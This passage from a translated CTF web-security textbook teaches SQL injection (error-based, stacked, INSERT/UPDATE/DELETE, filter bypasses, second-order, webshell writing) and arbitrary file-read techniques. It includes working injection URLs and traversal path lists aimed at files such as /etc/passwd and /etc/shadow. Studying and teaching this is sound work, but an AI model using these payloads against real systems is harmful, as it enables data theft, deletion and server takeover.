![图 1.42 结果](img/506531_1_En_1_Fig42_HTML.png)

从文档中可以看出，`updatexml()`函数的第二个参数在执行时应该是一个合法的 XPATH 路径。否则，它将在引发错误的同时输出传入的参数，如图 1.43 所示。

![图 1.43 结果](img/506531_1_En_1_Fig43_HTML.png)

利用此特性，以错误显示为例，将我们想要的敏感信息传递给`updatexml`函数的第二个参数。尝试访问链接`http://192.168.20.133/sql3.php?id=1' or updatexml(1, concat(0x7e,(select pwd from wp_user)),1)%23`，结果如图 1.44 所示。

![图 1.44 结果](img/506531_1_En_1_Fig44_HTML.png)

此外，当目标服务器启用多语句执行时，可以使用多语句执行来修改任意数据库数据。这种注入环境被称为堆叠 SQL 注入。

源代码片段见`sql4.php`。

```php
<?php
$db = new PDO("mysql:host=localhost:3306;dbname=test", 'root', 'root');
$sql = "SELECT title, content FROM wp_news WHERE id='". $_GET['id']."'" ;
try {
    foreach($db->query($sql) as $row) {
        print_r($row);
    }
} catch(PDOException $e) {
    echo $e->getMessage();
    die();
}
?>
```

在这种情况下，你可以在关闭单引号后执行任何 SQL 语句，例如尝试在浏览器中访问`http://192.168.20.133/sql4.php?id=1 %27;delete%20%20from%20wp_files;%23`。结果可见图 1.45。此操作已删除了表`wp_files`的所有数据。

![图 1.45 结果](img/506531_1_En_1_Fig45_HTML.png)

本节介绍了数值型 SQL 注入、联合查询注入、布尔盲注、时间盲注和报错型注入，作为高级 SQL 注入的基础。这些注入技术按数据泄露的难易程度优先排序：联合查询注入 > 报错型注入 > 布尔盲注 > 时间盲注。

堆叠注入不在排序范围内，因为它们通常需要与其他技术结合使用才能获取数据。

### 1.2.2 注入点

本节将从不同注入点位置的 SQL 语句语法来讨论 SQL 注入技术。

#### 1.2.2.1 SELECT 注入

`SELECT`语句用于查询数据记录，常用于显示界面，如新闻内容等。`SELECT`语句的语法如下。

```sql
SELECT
    [ALL | DISTINCT | DISTINCTROW ]
    [HIGH_PRIORITY]
    [STRAIGHT_JOIN]
    [SQL_SMALL_RESULT] [SQL_BIG_RESULT] [SQL_BUFFER_RESULT]
    [SQL_CACHE | SQL_NO_CACHE] [SQL_CALC_FOUND_ROWS]
    select_expr[, select_expr …]
    [FROM table_references
    [PARTITION partition_list]
    [WHERE where_condition]
    [GROUP BY {col_name | expr | position}
      [ASC | DESC], … [WITH ROLLUP]]
    [HAVING where_condition]
    [ORDER BY {col_name | expr | position}
      [ASC | DESC], …]
    [LIMIT {[offset,] row_count | row_count OFFSET offset}]
    [PROCEDURE procedure_name(argument_list)]
    [INTO OUTFILE 'file_name'
        [CHARACTER SET charset_name]
        export_options
      | INTO DUMPFILE 'file_name'
      | INTO var_name [, var_name]]
    [FOR UPDATE | LOCK IN SHARE MODE]]
```

1.  `select_expr`处的注入点



源代码显示在 `sqln1.php` 中。

```php
<?php
$conn = mysqli_connect("127.0.0.1", "root", "root", "test");
$res = mysqli_query($conn, "SELECT ${_GET['id']}, content FROM wp_news");
$row = mysqli_fetch_array($res);
echo "<center>";
echo "<h1>".$row['title']."</h1>";
echo "<br>";
echo "<h1>".$row['content']."</h1>";
echo "</center>";
?>
```

在这种情况下，你可以采用第 1.2.1.2 节中的时间盲注方法来获取敏感数据，但根据 MySQL 语法，我们有一种更好的方法，即使用 `AS` 别名关键字将查询结果直接显示到界面中。访问链接 `http://192.168.20.133/sqln1.php?id=(select%20pwd%20from%20wp_user)%20as%20title`，参见图 1.46。

![](img/506531_1_En_1_Fig46_HTML.png)

图 1.46

结果

1.  2.

    `table_reference` 处的注入点

将上面的 SQL 查询语句替换为以下内容。

```php
$res = mysqli_query($conn, "SELECT title FROM ${_GET['table']}");
```

我们仍然可以使用别名直接检索数据，例如

```sql
SELECT title FROM (SELECT pwd AS title FROM wp_user)x;
```

当然，如果你不知道确切的表名，可以先从 `information_schema.tables` 表中获取表名。

对于 `select_expr` 和 `table_reference` 注入点，如果用户输入被引号包裹，则需要先闭合引号。读者可以在本地测试具体语句。

1.  3.

    注入点在 `WHERE` 或 `HAVING` 之后。

SQL 查询语句如下。

```php
$res = mysqli_query($conn, "SELECT title FROM wp_news WHERE id = ${_GET[id]}");
```

这种情况在第 1.2.1 节“注入基础”中已经讨论过，是实际应用中最常见的情况。

注入点在 `HAVING` 之后的情况类似。

1.  4.

    注入点在 `GROUP BY` 或 `ORDER BY` 之后。

当你遇到一个不在 `WHERE` 之后的注入点时，尝试在你的本地 MySQL 环境中测试，看看在语句之后可以添加什么来确定注入点的位置，然后相应地进行注入。假设以下代码。

```php
$res = mysqli_query($conn, "SELECT title FROM wp_news GROUP BY ${_GET['title']}");
```

经过测试，发现 `title=id desc,(if(1,sleep(1),1))` 会使响应延迟 1 秒，因此你可以使用时间注入方法来获取敏感数据。

即使大多数开发者已经具备安全意识，本节的案例仍然广泛存在，主要原因是开发者在编写系统框架时无法使用预编译方法来处理此类参数。通过简单地对输入值进行白名单过滤，可以防御此类注入。

1.  5.

    注入点在 `LIMIT` 之后。

通过更改限制数量，页面将显示更多或更少的记录。由于语法限制，之前的字符注入方法不适用（`LIMIT` 之后只能注入数字）。或者，我们可以尝试基于 `SELECT` 语法使用 `PROCEDURE` 关键字进行注入，这仅适用于 MySQL 5.6 之前的版本，参见图 1.47。

![](img/506531_1_En_1_Fig47_HTML.png)

图 1.47

结果

也可以基于时间进行注入，如下所示。

```sql
PROCEDURE analyse((SELECT extractvalue(1, concat(0x3a, (IF(MID(VERSION(), 1, 1) LIKE 5,BENCHMARK(5000000, SHA1(1)), 1))))), 1)
```

`BENCHMARK` 语句的处理时间约为 1 秒。在某些情况下，如果我们拥有写权限，我们还可以使用 `INTO OUTFILE` 关键字在 Web 目录中写入 webshell。查询语句为 `SELECT xx INTO outfile "/tmp/xxx.php" LINES TERMINATED BY '<?php phpinfo();?>'`，参见图 1.48。

![](img/506531_1_En_1_Fig48_HTML.png)

图 1.48

结果

#### 1.2.2.2 INSERT 语句注入

`INSERT` 语句是一种将记录插入表中的语句类型，通常用于 Web 设计中添加新闻、用户注册和文章评论等场景。`INSERT` 语句的语法如下。

```sql
INSERT [LOW_PRIORITY | DELAYED | HIGH_PRIORITY] [IGNORE]
    [INTO] tbl_name
    [PARTITION (partition_name [, partition_name] ...)]
    [(col_name [, col_name] ...)]
    {VALUES | VALUE} (value_list) [, (value_list)] ...
    [ON DUPLICATE KEY UPDATE assignment_list]

INSERT [LOW_PRIORITY | DELAYED | HIGH_PRIORITY] [IGNORE]
    [INTO] tbl_name
    [PARTITION (partition_name [, partition_name] ...)]
    SET assignment_list
    [ON DUPLICATE KEY UPDATE assignment_list]

INSERT [LOW_PRIORITY | HIGH_PRIORITY] [IGNORE]
    [INTO] tbl_name
    [PARTITION (partition_name [, partition_name] ...)]
    [(col_name [, col_name] ...)]
    SELECT ...
    [ON DUPLICATE KEY UPDATE assignment_list]
```

通常，注入点位于字段名或字段值中，并且 `INSERT` 语句执行后没有响应消息。

1.  1.

    注入点位于 `tbl_name`

如果你能用注释字符注释掉后续语句，你就可以直接将特定数据插入到所需的表中，例如管理员表。例如，对于以下 SQL 语句。

```php
$res = mysqli_query($conn, "INSERT INTO {$_GET['table']} VALUES(2,2,2,2)");
```

开发者期望控制表的值为 `wp_news`，以便将记录插入到新闻表中。由于我们可以控制表名，因此可以访问 `http://192.168.20.132/insert.php?table=wp_user values(2,'newadmin','newpass')%23`，并参见图 1.49 查看访问前后 `wp_user` 表的内容。表中插入了一条新的管理员记录。

![](img/506531_1_En_1_Fig49_HTML.png)

图 1.49

结果

1.  2.

    注入点位于 `VALUES` 中。

假设以下 SQL 语句。

```sql
INSERT INTO wp_user VALUES(1, 1, 'controllable location');
```

你可以闭合单引号，然后插入另一条记录。通常，管理员和普通用户在同一张表中。注入语句如下。

```sql
INSERT INTO wp_user VALUES(1, 0, '1'), (2, 1, 'aaaa');
```

如果用户表的第二个字段代表管理员权限标志，则可以插入一个管理员用户。在某些情况下，我们还可以将数据插入到可以显示回用户的字段中，以快速获取数据。假设最后一个字段的数据将显示在页面上，则可以使用以下语句注入第一个用户的密码。

```sql
INSERT INTO wp_user VALUES(1, 1, '1'), (2, 2, (SELECT pwd FROM wp_user LIMIT 1));
```

#### 1.2.2.3 UPDATE 注入

`UPDATE` 语句用于更新数据库记录，例如用户修改文章、个人信息等。`UPDATE` 语句的语法如下。

```sql
UPDATE [LOW_PRIORITY] [IGNORE] table_reference
    SET assignment_list
    [WHERE where_condition]
    [ORDER BY ...]
    [LIMIT row_count]

value:
    {expr | DEFAULT}

assignment:
    col_name = value

assignment_list:
    assignment [, assignment] ...
```

例如，让我们以注入点在 `SET` 之后为例。一个正常的更新语句如图 1.50 所示，你可以看到原始 `wp_user` 表第 2 行的 `id-data` 已被修改。

![](img/506531_1_En_1_Fig50_HTML.png)

图 1.50

结果

当 `id-data` 可控时，可以修改多个字段的数据，如下所示

```sql
UPDATE wp_user SET id=3, user='xxx' WHERE user = '23';
```

利用其余注入点的方法与 `SELECT` 语句的注入方法类似。

#### 1.2.2.4 DELETE 注入



大多数 DELETE 注入发生在 WHERE 关键字之后。假设 SQL 语句如下。
```php
$res = mysqli_query($conn, "DELETE FROM wp_news WHERE id = {$_GET['id']}");
```
DELETE 语句的目的是从表中删除所有数据或指定的行。注入 `id` 参数会无意中使 WHERE 之后的条件为真，导致整个 `wp_news` 数据被删除，参见图 1.51。
![](img/506531_1_En_1_Fig51_HTML.png)

图 1.51

结果

为确保不干扰正常数据，通常使用 `'and sleep(1)'` 方法来确保 WHERE 的条件为假，防止语句被成功执行，参见图 1.52。
![](img/506531_1_En_1_Fig52_HTML.png)

图 1.52

结果

### 1.2.3 注入与防御

本节将介绍常见的防御措施以及几种绕过方法，重点是为读者提供绕过思路。

#### 1.2.3.1 字符替换

为了防御 SQL 注入，一些开发者简单地替换或阻止包含 `SELECT` 和 `FROM` 等关键字的请求。

1.  过滤空格

除了空格，`%0a`、`%0b`、`%0c`、`%0d`、`%09`、`%a0`（均为 URL 编码，`%a0` 仅在某些字符集中有效）以及 `/**/` 组合、括号等都可以在代码中替代空格。假设 PHP 源代码如下。
```php
<?php
$conn = mysqli_connect("127.0.0.1", "root", "root", "test");
$id = $_GET['id'];
echo "before replace id: $id";
$id = str_replace(" ", "", $id); // Remove space
echo "after replace id: $id";
$sql = "SELECT title, content FROM wp_news WHERE id=". $id;
$res = mysqli_query($conn, $sql);
$row = mysqli_fetch_array($res);
echo "<center>";
echo "<h1>". $row['title']." </h1>";
echo "<br>";
echo "<h1>". $row['content']." </h1>";
echo "</center>";
?>
```
使用之前的 payload 会导致 SQL 查询失败（参见图 1.53），因为空格被剥离，页面上不会显示标题。将 payload 中的空格替换为 `"%09"`。结果如图 1.54 所示。
![](img/506531_1_En_1_Fig53_HTML.png)

图 1.53

结果

![](img/506531_1_En_1_Fig54_HTML.png)

图 1.54

结果

2.  过滤 SELECT

在将 `SELECT` 替换为 `null` 的情况下，可以使用嵌套形式，例如 `SESELECTLECT`，它被过滤后又变回 `SELECT`。
```php
$id = str_replace(" ", "", $id);
```
替换为
```php
$id = str_replace("SELECT", "", $id);
```
访问 `http://192.168.20.132/replace.php?id=-1%09union%09selselectect%091,2`，结果如图 1.55 所示。
![](img/506531_1_En_1_Fig55_HTML.png)

图 1.55

结果

3.  大小写匹配

在 MySQL 中，关键字不区分大小写，因此如果只匹配 `"SELECT"`，可以使用混合大小写（如 `"sEleCT"`）轻松绕过。

4.  正则匹配

正则匹配关键字 `"\bselect\b"` 可以通过使用类似 `"/*!50000select*/"` 的方式绕过，参见图 1.56。
![](img/506531_1_En_1_Fig56_HTML.png)

图 1.56

结果

5.  替换了单引号或双引号，忘记了反斜杠

当遇到以下注入点时。
```php
$sql = "SELECT * FROM wp_news WHERE id = 'controllable 1' AND title = 'controllable 2'"
```
可以构造以下语句来绕过过滤。
```php
$sql = "SELECT * FROM wp_news WHERE id = 'a\' AND title = 'OR sleep(1)#'"
```
第一个可控点的反斜杠转义了可控点 1 预设的单引号，导致可控点 2 转义了单引号，参见图 1.57。
![](img/506531_1_En_1_Fig57_HTML.png)

图 1.57

结果

如你所见，`sleep()` 被成功执行，表明可控点 2 位置已成功转义了引号。可以使用 UNION 注入获取敏感信息，参见图 1.58。
![](img/506531_1_En_1_Fig58_HTML.png)

图 1.58

结果

#### 1.2.3.2 转义引号

SQL 注入的关键点在于转义引号，开发者通常对用户输入进行全局 `addslashes` 处理，即对单引号、反斜杠等字符进行转义，例如将 `"'"` 转为 `"\'"`。在这种情况下，SQL 注入似乎不存在，但在某些条件下仍然可以被突破。

1.  编码与解码

开发者经常使用 `urldecode`、`base64_decode` 或自定义加密/解密函数等解码函数。当用户输入进入 `addslashes` 函数时，数据被编码，引号无法被转义，如果解码后的输入直接与 SQL 语句组合，就可能导致 SQL 注入。宽字节注入是字符集转换导致注入的经典案例。感兴趣的读者可以查阅相关文档了解更多。

2.  意外的输入点

例如，在 PHP 中，开发者通常会忘记上传文件名、HTTP 头和 `$_SERVER['PHP_SELF']` 等变量。因此这些变量没有过滤，导致注入。

3.  二次注入

二次注入的根本原因是开发者相信从数据库中取出的数据是无害的。假设当前数据表如图 1.59 所示，用户输入的用户名 `admin'or'1` 被转义为 `admin\'or\'1`，因此 SQL 语句为。
```sql
INSERT INTO wp_user VALUES(2, 'admin\'or\'1', 'some_pass');
```
![](img/506531_1_En_1_Fig59_HTML.png)

图 1.59

结果

此时，由于引号被转义，没有产生注入，数据正常入库，参见图 1.60。
![](img/506531_1_En_1_Fig60_HTML.png)

图 1.60

结果

然而，当再次使用此用户名时（通常用于会话信息），代码如下。
```php
<?php
$conn = mysqli_connect("127.0.0.1", "root", "root", "test");
$res = mysqli_query($conn, "SELECT username FROM wp_user WHERE id=2");
$row = mysqli_fetch_array($res);
$name = $row["username"];
$res = mysqli_query($conn, "SELECT password FROM wp_user WHERE username='$name'");
?>
```
当名称组合到 SQL 语句中时，变成如下 SQL 语句，产生 SQL 注入。
```sql
SELECT password FROM wp_user WHERE username = 'admin' or'1';
```

4.  字符串截断

在 header、title 等位置，开发者可能将标题限制为不超过 10 个字符，超出部分将被截断。例如，PHP 代码如下。
```php
<?php
$conn = mysqli_connect("127.0.0.1", "root", "root", "test");
$title = addslashes($_GET['title']);
$title = substr($title1, 0, 10);
echo "<center>$title</center>";
$content = addslashes($_GET['content']);
$sql = "INSERT INTO wp_news VALUES(2, '$title', '$content')";
$res = mysqli_query($conn, $sql);
?>
```
假设攻击者输入 `"aaaaaaaaa'"`，它被自动转义为 `"aaaaaaaaa\'"`，由于字符长度限制被截断为 `"aaaaaaaaa\"`，这转义了前面的单引号，从而可以在 content 处进行注入。让我们采用 VALUES 注入方法，访问 `http://192.168.20.132/insert2.php?title=aaaaaaaaa'&content=,1,1),(3,4, (select%20pwd%20from%20wp_user%20limit%201),1)%23`，可以看到数据表 `wp_news` 中添加了两行，参见图 1.61。
![](img/506531_1_En_1_Fig61_HTML.png)

图 1.61

结果

### 1.2.4 注入的影响



我们已经介绍了 SQL 注入的基础知识和绕过方法，那么注入的影响有哪些呢？以下是作者在该领域的经验总结。

*   如果你拥有写入权限，可以使用 `INTO OUTFILE` 或 `DUMPFILE` 直接写入 Web 目录，或者写入文件后结合包含漏洞的文件来实现代码执行，参见图 1.62。

*   使用 `load_file()` 函数，在拥有文件读取权限的情况下读取源代码和配置信息，以访问敏感数据。

*   提权，获取更高用户或管理员权限，绕过登录，添加用户，调整用户权限等，从而在目标网站上拥有更多管理功能。

*   控制模板、缓存等文件的内容，通过注入数据库查询数据来获取权限或删除、读取特定的关键文件。

*   当可以执行多条语句时，控制整个数据库，包括任意数据、任意字段长度等。

*   在 SQL Server 等数据库中，可以直接执行系统命令。

![](img/506531_1_En_1_Fig62_HTML.png)

图 1.62

结果

### 1.2.5 SQL 注入总结

本节仅介绍了 CTF 中最直接的一些要点，而实际竞赛会结合许多特性和功能。MySQL 注入挑战可以使用多种过滤方法，并且由于 SQL 服务器在实现上的差异，即使是相同的功能也可能有多种实现方式，挑战还会包含一些不常用的功能。因此，为了应对挑战或更好地理解 SQL 注入原理，至关重要的是根据不同的 SQL 服务器类型查找相关信息，找出哪些模糊测试方法过滤了字符、函数、关键字等，在文档中寻找具有相同功能但不包含被过滤关键字的替代方案，最终绕过相关防御。

一些平台如 `sqli-labs` ([`​github.​com/​Audi-1/​sqli-labs`](https://github.com/Audi-1/sqli-labs)) 提供了不同过滤级别的注入挑战，涵盖了大多数挑战点。通过练习和总结，我们总能找到必要的组合来解决竞赛中的挑战。

## 1.3 任意文件读取漏洞

所谓的文件读取漏洞，是指攻击者可以通过某种手段读取服务器上开发者不允许其读取的文件。从整个攻击过程来看，它通常被用作资产信息收集的强大补充方法，服务器的各种配置文件、以文件形式存储的密钥、服务器信息（包括正在执行的进程信息）、历史命令、网络信息、应用程序源代码和二进制程序，都是攻击者在该漏洞触发点窥探的目标。

文件读取漏洞通常意味着攻击者即将完全控制服务器。当然，如果服务器严格按照标准安全规范部署，即使应用程序中存在可利用的文件读取漏洞，攻击者也很难获取有价值的信息。文件读取漏洞几乎存在于所有可以部署 Web 应用程序的编程语言中。当然，这里的“存在”本质上不是语言本身的问题，而是开发者在开发过程中对意外情况考虑不足所导致的疏忽。

一般来说，Web 应用程序框架或中间件的开发者非常关注代码的可重用性，因此一些 API 接口的定义非常开放，以尽可能给予二次开发者最大的自由度。在实际情况中，许多开发者在二次开发过程中过于信任 Web 应用程序框架或中间件层实现的安全机制，在没有仔细理解安全机制的情况下，盲目依赖应用程序框架和中间件的安全机制，仅根据简单的 API 文档进行开发。不幸的是，Web 应用程序框架或中间件的开发者可能不会在文档中说明 API 函数的具体实现原理、可接受的参数范围以及可预见的安全问题。

业界公认的代码库通常被称为“轮子”，程序可以使用这些“轮子”显著减少重复性工作。如果“轮子”中存在漏洞，那么“轮子”代码会被程序员多次重复使用，漏洞也会被层层传递，并且随着对底层“轮子”代码的不断引用，“轮子”代码中的安全风险对于处于“调用链”顶端的开发者来说几乎是不可见的。

对于安全人员来说，深入挖掘 Web 应用程序框架漏洞，耐心地将调用链追溯到其根源，也是一个严峻的挑战。

此外，还存在一种开发者无法通过代码控制的任意文件读取漏洞。这种情况下的漏洞通常是由 Web 服务器的问题或不安全的服务器配置引起的。Web 服务器运行的主要机制是从服务器读取代码或资源文件，然后将代码文件传输给解释器或 CGI 程序执行，最后将执行结果和资源文件反馈给客户端用户。其中存在的许多文件操作很可能被攻击者干预，导致意外的文件读取以及将代码文件错误地用作资源文件。

### 1.3.1 文件读取漏洞的常见触发点

#### 1.3.1.1 Web 应用程序语言

不同的 Web 语言有不同的文件读取漏洞触发点。本节以不同的 Web 文件读取漏洞为例，介绍具体的漏洞场景。

1.  1.

    PHP

关于 PHP 标准函数中文件读取的部分将不详细介绍。这些函数包括但不限于：`file_get_ contents()`、`file()`、`fopen()` 函数（以及文件指针操作函数 `fread()`、`fgets()` 等）、与文件包含相关的函数（`include()`、`require()`、`include_once()`、`require_once()` 等），以及通过 PHP 执行系统命令来读取文件的函数（`system()`、`exec()` 等）。这些函数在 PHP 应用程序中非常常见，因此在整个 PHP 代码审计过程中，审计人员会重点关注这些函数。这里的一些读者可能会有疑问：既然这些函数如此危险，为什么开发者还要将输入数据动态地作为参数传递给它们？因为现在的 PHP 开发技术越来越倾向于单入口、多层级、多通道模式，这涉及到 PHP 文件之间密集且频繁的调用。为了编写具有高可重用性的文件函数，开发者需要向这些函数传递一些动态信息（例如文件名的动态部分）（参见图 1.63）。如果不在程序入口处使用 `switch` 等分支语句来控制动态输入的数据，攻击者很容易注入恶意路径，从而实现任意文件读取甚至任意文件包含。

![](img/506531_1_En_1_Fig63_HTML.png)

图 1.63

代码示例



除了上述标准库函数外，许多常见的 PHP 扩展也提供了可以读取文件的函数。例如，`php-curl`扩展、涉及文件访问操作的 PHP 模块（数据库相关扩展、图像相关扩展）、可能导致 XXE 的 XML 模块等。使用外部库函数读取任意文件的 CTF 挑战并不多见。后续章节将结合示例分析相关挑战。

与其他语言不同，PHP 允许用户指定打开的文件不是简单的路径，而是一个文件流。我们可以将其理解为 PHP 提供的一组协议。例如，在浏览器中输入`http://host:port/xxx`后，可以通过 HTTP 请求远程服务器上的相应文件。在 PHP 中，有许多功能不同但形式相似的协议，统称为 Wrapper。最典型的协议是`php://`协议。更有趣的是，PHP 为开发者提供了编写自定义 Wrapper 的接口（`stream_wrapper_register`）。

除了 Wrapper，PHP 中另一个独特的机制是 Filter，其功能是对当前 Wrapper 执行特定处理（例如将当前文件流的内容转换为大写）。

对于自定义 Wrapper，Filter 需要开发者通过`stream_filter_register`进行注册。此外，PHP 中一些内置 Wrapper 会附带 Filter，例如`php://`协议。存在如图 1.64 所示类型的 Filter。
![Fig. 1.64](img/506531_1_En_1_Fig64_HTML.png)

Fig. 1.64

Filter

PHP 的 Filter 功能为我们读取任意文件提供了许多便利。假设服务器端`include`函数的路径参数可控，在正常情况下，它会将目标文件解析为 PHP 文件。如果被解析的文件中存在`<?php`等 PHP 相关标签，标签内的内容将作为 PHP 代码执行。

如果我们直接将包含此 PHP 代码的文件名传递给`include`函数，由于 PHP 代码被执行，无法以可视文本形式泄露 PHP 代码。但此时可以通过使用 Filter 来避免这种情况。

例如，更常见的 Base64 相关 Filter 可以将文件流编码为 Base64 形式，这样读取的文件内容中就不会出现 PHP 标签。更严重的是，如果服务器上启用了远程文件包含选项`allow_url_include`，我们可以直接执行远程 PHP 代码。

当然，PHP 默认携带的这些 Wrapper 和 Filter 可以通过`php.ini`禁用。建议阅读 PHP 关于 Wrapper 和 Filter 的源代码，以更深入地理解相关内容。

在实际遇到的 PHP 文件包含问题中，我们可能会遇到三种情况：①文件路径前半部分可控，后半部分不可控；②文件路径后半部分可控，前半部分不可控；③文件路径中间部分可控。

对于第一种情况，在较低的 PHP 和容器版本中，可以使用`\x00`进行截断，其对应的 URL 编码是`%00`。当服务器上存在文件上传功能时，也可以使用`zip://`或`phar://`协议直接包含文件并执行 PHP 代码。

对于第二种情况，我们可以使用符号组合`../`进行目录遍历以直接读取文件，但这种情况下无法使用 Wrapper。如果服务器使用`include`或其他文件包含函数，我们将无法读取 PHP 文件中的 PHP 代码。

第三种情况与第一种情况类似，但无法使用 Wrapper 进行文件包含。

##### Python

与 PHP 不同，Python 的 Web 应用程序倾向于通过其模块启动服务，然后通过中间件和代理服务将整个 Web 应用程序呈现给用户。用户与 Web 应用程序本身的交互包括对服务器资源文件的请求，这使得意外读取文件变得容易。因此，由于资源文件交互缺乏统一标准，我们在 Python 框架中看到了许多任意文件读取漏洞。漏洞通常出现在框架请求静态资源文件的部分，即最终读取文件内容的`open`函数，但它们通常是由框架开发者忽略 Python 函数特性（如`os.path.join()`）引起的。

```python
>>> os.path.join("/a","/b")
'/b'
```

许多开发者判断用户传递的路径不包含`.`以确保用户在读取资源时不会遍历目录，然后将用户输入代入`os.path.join`的第二个参数，但如果用户传递`/`，仍然可以遍历到根目录，从而导致读取任意文件。

除了 Python 框架容易出现此类问题外，许多涉及文件操作的应用程序也可能由于滥用`open`函数和模板渲染不当而导致任意文件读取。例如，用户输入的一些数据作为文件名的一部分存储在服务器上（常用于身份验证服务或日志服务），处理后的用户输入数据也用作索引，在获取文件内容的部分查找相关文件。这为攻击者提供了执行目录遍历的方法。

例如，在 CTF 在线竞赛中，Python 开发者调用不安全的解压缩模块解压压缩文件，导致文件解压后发生目录遍历。当然，解压文件时目录遍历的危险在于覆盖服务器上的现有文件。

另一种情况是攻击者构造软链接并将其放入压缩包中。解压后的内容将直接指向服务器上的相应文件。当攻击者访问解压后的链接文件时，链接将返回文件的相应内容。这将在后续章节中详细分析。与 PHP 类似，Python 的某些模块可能通过 XXE 读取文件。

此外，Python 的模板注入、反序列化等漏洞在一定程度上也会导致任意文件读取。当然，最严重的危害仍然是导致任意命令执行。

##### Java

除了由函数`FileInputStream`或 XXE 结果引起的文件读取外，一些 Java 模块还支持`file://`协议，这是 Java 应用程序中最常读取任意文件的地方，例如 Spring Cloud Config Server 路径遍历和任意文件读取漏洞（CVE-2019-3799）、Jenkins 任意文件读取漏洞（CVE-2018-1999002）等。

##### Ruby

Ruby 的任意文件读取漏洞在 CTF 在线竞赛中通常与 Rails 框架相关。迄今为止，我们已知的通用漏洞包括 Ruby On Rails 远程代码执行（CVE-2016-0752）、Ruby On Rails 路径遍历和任意文件读取（CVE-2018-3760）、Ruby On Rails 路径遍历和任意文件读取（CVE-2019-5418）。我在 CTF 竞赛中遇到过 Ruby On Rails 远程代码执行漏洞（CVE-2016-0752）。

##### Node

目前已知 Node.js 的 express 模块存在任意文件读取漏洞（CVE-2017-14849），但作者尚未遇到相关 CTF 挑战。CTF 中 Node 的文件读取漏洞通常是模板注入、代码注入等。

#### 1.3.1.2 中间件/服务器相关

不同的中间件/服务器也可能存在文件读取漏洞。本节将以不同中间件/服务器上的文件读取漏洞为例进行介绍。

###### Nginx 错误配置




###### 文件读取漏洞

Nginx 配置错误导致的文件读取漏洞在 CTF 线上比赛中经常出现，尤其是在与 Python-Web 应用程序结合使用时。这是因为 Nginx 通常被认为是 Python-Web 反向代理的最佳实现。然而，其配置文件如果配置不当，很容易导致严重问题。例如：

```
location /static {
    alias /home/myapp/static/;
}
```

如果配置文件包含上述配置选项，维护人员或开发人员可能希望用户访问静态目录（通常是静态资源目录）。但是，如果用户请求的 Web 路径是 `/static./`，将其拼接到 `alias` 中就变成了 `/home/myapp/static/../`，这将导致目录遍历，从而产生目录遍历漏洞，并遍历到 `myapp` 目录。此时，攻击者可以随意下载 Python 源代码和字节码文件。注意：该漏洞是由于 `location` 末尾缺少“/”限制，允许 Nginx 匹配路径 `static`，然后将其余部分拼接到 `alias` 中。`/static.../`，Nginx 不认为这是跨目录，而是将其视为一个完整的目录名。

## 1. 数据库

许多数据库可以执行文件读取操作，因此让我们以 MySQL 为例。

MySQL 的 `load_file()` 函数可以读取文件，但使用 `load_file()` 函数读取文件首先需要具有 `FILE` 权限的数据库配置（数据库 root 用户通常拥有此权限），其次需要执行 `load_file()` 函数的 MySQL 用户/组对目标文件具有可读权限（许多配置文件对所有组/用户可读），主流 Linux 系统还要求 Apparmor 配置目录白名单（默认情况下，白名单仅限于 MySQL 相关目录），这“工作量很大”。即使有如此严格的利用条件，我们仍然经常在 CTF 线上比赛中遇到文件读取挑战。

还有另一种读取文件的方法，但与 `load_file()` 文件读取函数不同，这需要执行完整的 SQL 语句，即 `load data infile`。这同样需要 `FILE` 权限，但很少见，因为除了在对 MySQL 进行 SSRF 攻击的特殊情况下，很少有情况可以直接执行完整的非基本 SQL 语句。

## 2. 软链接

bash 命令 `ln -s` 创建一个指向指定文件的软链接文件，然后将软链接文件上传到服务器，当我们再次请求访问该链接文件时，我们请求的是它在服务器上指向的文件。

## 3. FFmpeg

2017 年 6 月，在 FFmpeg 中发现了一个任意文件读取漏洞。CISCN 比赛中展示了一个 CTF 线上挑战（解题报告见 [`www.cnblogs.com/iamstudy/articles/2017_quanguo_ctf_web_writeup.html`](http://cnblogs.com/iamstudy/articles/2017_quanguo_ctf_web_writeup.html)），该挑战利用了此漏洞。

## 4. Docker-API

Docker-API 可以控制 Docker 的行为，通常通过 UNIX 套接字通信，但也可以直接通过 HTTP 通信。当我们遇到 SSRF 漏洞时，特别是如果可以通过 SSRF 漏洞与 UNIX 套接字通信，我们可以操作 Docker-API 将本地文件加载到新的 Docker 容器中进行读取（使用 Docker 的 `ADD` 和 `COPY` 操作）。

#### 1.3.1.3 客户端相关

客户端也存在文件读取漏洞，主要基于 XSS 漏洞来读取本地文件。

## 1. 浏览器/Flash XSS

一般来说，许多浏览器禁用了与读取本地文件相关的 JavaScript 操作，例如请求远程网站，如果其 JavaScript 代码使用 `File` 协议读取客户端的本地文件，可能会由于同源策略而失败。然而，在浏览器开发过程中的操作可以绕过这些措施，例如 2017 年 8 月发现的 Safari 客户端本地文件读取漏洞。

## 2. MarkDown 语法解析器 XSS

与 XSS 类似，Markdown 解析器也具有一定的解析 JavaScript 的能力。然而，大多数解析器不像浏览器那样限制对本地文件读取的操作，也很少有类似同源策略的安全保障。

### 1.3.2 文件读取漏洞的常见读取路径

#### 1.3.2.1 Linux

## 1. Flag 文件名（相对路径）

在 CTF 比赛中，有时我们需要猜测或模糊测试真实的 flag 文件名。请注意以下文件名和后缀，并根据挑战信息和挑战环境自行判断...

```
/../../../../../../../../../../../../../../../flag(.txt|.php|.pyc|.py...)
/flag(.txt|.php|.pyc|.py...)
[dir_you_know]/flag(.txt|.php|.pyc|.py...)
/../../../../../../../../../../../../../../../etc/flag(.txt|.php|.pyc|.py)
/etc/flag(.txt|.php|.pyc|.py...)
/../../../../../../../../../../../../../../../tmp/flag(.txt|.php|.pyc|.py...)
/../../../../../../../../../../../../../../../root/flag(.txt|.php|.pyc|.py...)
/../../../../../../../../../../../../../../../home/flag(.txt|.php|.pyc|.py)
/home/flag(.txt|.php|.pyc|.py...)
/../../../../../../../../../../../../../../../home/[user_you_know]/flag(.txt|.php|.pyc|.py...)
```

## 2. 服务器信息（绝对路径）

以下是 CTF 线上比赛中你需要了解的常见部分列表。建议读者在阅读本书后浏览这些文件，并了解未列出的常见文件。

###### (1) /etc 目录

`/etc` 目录主要包含各种应用程序或系统配置文件，因此其文件是文件读取的主要目标。

###### (2) /etc/passwd

`/etc/passwd` 文件是 Linux 系统文件，存储用户信息及其工作目录，所有用户/组可读，通常用作确定 Linux 系统中是否存在文件读取漏洞的基线。读取此文件可以告诉我们系统上存在哪些用户，他们属于哪个组，以及他们的工作目录。

###### (3) /etc/shadow

